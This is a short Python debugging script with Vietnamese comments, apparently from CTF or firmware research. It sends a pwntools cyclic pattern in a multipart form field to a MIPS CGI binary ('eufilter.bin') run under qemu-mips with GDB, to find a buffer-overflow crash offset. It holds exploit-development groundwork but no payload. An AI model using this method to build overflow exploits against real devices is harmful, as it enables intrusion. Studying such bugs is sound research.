#!/usr/bin/env python3
# debug_offset.py - Tìm offset chính xác
import subprocess, os

def make_multipart(name_val: bytes, boundary: bytes = b"BOUNDARY") -> bytes:
    body  = b"--" + boundary + b"\r\n"
    body += b'Content-Disposition: form-data; name="name"\r\n\r\n'
    body += name_val + b"\r\n"
    body += b"--" + boundary + b"\r\n"
    body += b'Content-Disposition: form-data; name="id_photo"; filename="a.jpg"\r\n'
    body += b"Content-Type: image/jpeg\r\n\r\n"
    body += b"JPEG\r\n"
    body += b"--" + boundary + b"--\r\n"
    return body

# Tạo cyclic pattern (pwntools)
from pwn import cyclic, cyclic_find, p32
pattern = cyclic(200, n=4)
body = make_multipart(pattern)

env = {
    "REQUEST_METHOD":  "POST",
    "CONTENT_TYPE":    f"multipart/form-data; boundary=BOUNDARY",
    "CONTENT_LENGTH":  str(len(body)),
    "QUERY_STRING":    "url=discord.com",
    "PATH_INFO":       "",
}

print("[*] Running with cyclic pattern via qemu-mips...")
proc = subprocess.run(
    ["qemu-mips", "-g", "1234", "./eufilter.bin"],
    input=body,
    env={**os.environ, **env},
    capture_output=True,
)
print("[*] Done, attach GDB to port 1234 to see crash")